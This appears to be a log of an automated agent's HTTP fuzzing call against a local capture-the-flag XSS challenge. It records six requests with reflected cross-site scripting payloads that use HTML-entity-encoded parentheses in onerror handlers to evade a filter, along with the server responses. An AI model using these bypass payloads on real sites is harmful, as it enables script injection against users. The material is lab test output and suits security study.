# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N3sUHUGUk6YPJifrTcFs9ytepP
- **Identifier**: entity_bypass_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: Sorry you can't use
max-body-size: 1200
max-requests: 8
method: GET
query:
    name: '{{params(p)}}'
redirect-times: 3
runtime_id: d026eddd-2366-494c-a5fc-6b239f6a97c4
timeout: 10
url: http://127.0.0.1:33076/page
variables:
    p:
        - x" onerror=alert&#40;&apos;XSS&apos;&#41; x="
        - x" onerror=confirm&#40;1&#41; x="
        - x" onerror=alert(1) x="
        - onerror
        - alert
        - script
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 941,
      "duration_ms": 206,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "Sorry you can't use",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 253,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 941\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-571430095.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 941\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1117,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 929,
      "duration_ms": 211,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "Sorry you can't use",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 233,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 929\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=confirm\u0026#40;1\u0026#41; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2125187459.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 929\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=confirm\u0026#40;1\u0026#41; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1105,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 817,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "Sorry you can't use",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  18 |             \u003cdiv class=\"box\"\u003e\n  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 \u003e                     \u003cdiv class=\"solution-text\"\u003eSorry you can't use: '('\u003c/div\u003e\n                                                       ^~~~~~~~~~~~~~~~~~~~         \n  22 |                     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"\"\u003e\n  24 |                 \u003c/form\u003e\n"
      ],
      "path": "/page?name=x%22+onerror%3Dalert%281%29+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=x%22+onerror%3Dalert%281%29+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 215,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:39 GMT\r\nContent-Length: 817\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \u003cdiv class=\"solution-text\"\u003eSorry you can't use: '('\u003c/div\u003e\n                    \n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-3812328898.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:39 GMT\r\nContent-Length: 817\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \u003cdiv class=\"solution-text\"\u003eSorry you can't use: '('\u003c/div\u003e\n                    \n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 972,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%281%29+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 903,
      "duration_ms": 216,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "Sorry you can't use",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=onerror",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=onerror HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 187,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 903\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"onerror\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-3881760723.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 903\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"onerror\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1079,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=onerror"
    },
    {
      "artifact_error": null,
      "body_size": 901,
      "duration_ms": 200,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "Sorry you can't use",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=alert",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=alert HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 185,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 901\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"alert\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2162245048.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 901\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"alert\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1077,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=alert"
    },
    {
      "artifact_error": null,
      "body_size": 902,
      "duration_ms": 206,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "Sorry you can't use",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=script",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=script HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 186,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 902\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"script\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-4019013590.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:11:40 GMT\r\nContent-Length: 902\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"script\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1078,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=script"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-results-527747214.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=3 ===
[info] [3/6] http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%281%29+x%3D%22 -> status=200, body=817 bytes, duration=25ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/6] http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22 -> status=200, body=941 bytes, duration=206ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:33076/page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22 -> status=200, body=929 bytes, duration=211ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:33076/page?name=onerror -> status=200, body=903 bytes, duration=216ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:33076/page?name=alert -> status=200, body=901 bytes, duration=200ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:33076/page?name=script -> status=200, body=902 bytes, duration=206ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-results-527747214.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:6]

--- Request #1 ---
URL: http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22
Path: /page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22
HTTPS: false
Status: 200
Size: 941 bytes
Duration: 206ms
request #1 packet (preview):
GET /page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22 HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-571430095.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:11:40 GMT
Content-Length: 941


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&#40;&apos;XSS&apos;&#41; x="">
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #2 ---
URL: http://127.0.0.1:33076/page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22
Path: /page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22
HTTPS: false
Status: 200
Size: 929 bytes
Duration: 211ms
request #2 packet (preview):
GET /page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22 HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2125187459.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:11:40 GMT
Content-Length: 929


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
